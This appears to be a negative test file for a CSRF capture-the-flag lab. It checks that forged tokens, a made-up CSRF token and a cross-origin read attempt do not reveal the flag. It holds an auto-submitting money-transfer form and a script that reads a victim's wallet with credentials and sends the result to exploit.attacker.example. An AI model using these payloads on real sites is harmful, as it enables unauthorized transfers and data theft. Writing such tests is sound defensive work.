import { assert, type Ctx } from '../../cli/harness.ts';
const deliver = async (c: Awaited<ReturnType<Ctx['enter']>>, page: string, url?: string) => {
  await c.post('/exploit-server', { html: page });
  return c.post('/exploit-server/deliver', url ? { url } : {});
};
const form = (token: string) =>
  '<form method="post" action="https://app.northwind.example/transfer"><input name="csrf" value="' +
  token +
  '"><input name="to" value="you"><input name="amount" value="50"></form><script>document.forms[0].submit()</script>';

export default async function negative(ctx: Ctx) {
  const anon = ctx.anon();
  assert((await anon.get('/workbench')).status === 401, 'anonymous request must be rejected');
  assert((await anon.get('/enter')).status === 401, '/enter without token');
  assert(
    (await anon.get('/enter?token=' + ctx.forgeToken('wrong-secret', 'u_x'))).status === 401,
    'forged token',
  );

  const c = await ctx.enter('u_normal');
  const clean = (r: { text: string }, what: string) =>
    assert(
      !r.text.includes(ctx.flag('u_normal')),
      what + ' must not reveal the flag: ' + r.text.slice(0, 600),
    );
  clean(await c.get('/workbench'), 'workbench');
  await deliver(c, form('deadbeefdeadbeefdeadbeefdeadbeef'));
  clean(await c.get('/objective'), 'made-up token');
  await deliver(
    c,
    "<script>fetch('https://app.northwind.example/wallet',{credentials:'include'}).then(r=>r.text()).then(t=>fetch('https://exploit.attacker.example/c?'+t))</script>",
  );
  clean(await c.get('/exploit-server/log'), 'cross-origin read of the victim token');
  clean(await c.get('/objective'), 'after read attempt');
  assert(ctx.flag('u_normal') !== ctx.flag('u_other'), 'flags differ per tenant');
}
